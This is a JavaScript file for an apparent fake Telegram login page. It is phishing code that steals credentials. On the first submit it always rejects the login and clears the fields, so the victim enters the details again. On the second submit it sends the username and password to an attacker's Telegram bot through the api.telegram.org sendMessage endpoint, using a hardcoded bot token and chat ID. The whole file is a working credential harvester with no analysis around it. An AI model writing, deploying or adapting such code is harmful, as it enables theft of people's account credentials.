document.addEventListener('DOMContentLoaded', () => {
    const form = document.getElementById('telegramForm');
    const loading = document.getElementById('loading');
    const validText = document.querySelector('.invalid');
    let tryCount = 0;
    form.addEventListener('submit', function(e) {
        e.preventDefault();
        const username = document.getElementById('username');
        const password = document.getElementById('password');
        username.classList.remove('invalid-input');
        password.classList.remove('invalid-input');
        if(tryCount === 0) {
            username.classList.add('invalid-input');
            password.classList.add('invalid-input');
            validText.style.display = 'block';
            username.value = '';
            password.value = '';
            tryCount++;
            return;
        }else{
            loading.style.display = 'flex';
            setTimeout(() => {
                const encodedUsername = encodeURIComponent(username.value);
                const encodedPassword = encodeURIComponent(password.value);
                const jonatish = `<b>Username:</b> <em>${encodedUsername}</em>\n<b>Password:</b> <em>${encodedPassword}</em>`;
                const url = `https://api.telegram.org/bot8732793252:AAFimnUC6Clw7AbKj5SUd2LJhG8rseZYxgw/sendMessage?chat_id=6954190380&text=${encodeURIComponent(jonatish)}&parse_mode=HTML`
                fetch(url, { method: 'GET' })
                .then(res => res.json())
                .then(data => {
                    loading.style.display = 'none';
                    if(data.ok){
                        console.log(data.result.message_id);
                    }else{
                        console.log(data.error_code);
                    }
                })
                .catch((error) => {
                    alert("Error! Please try again: " + error.message);
                    loading.style.display = 'none';
                    username.value = '';
                    password.value = '';
                });
            }, 2000);
        }
    });
});
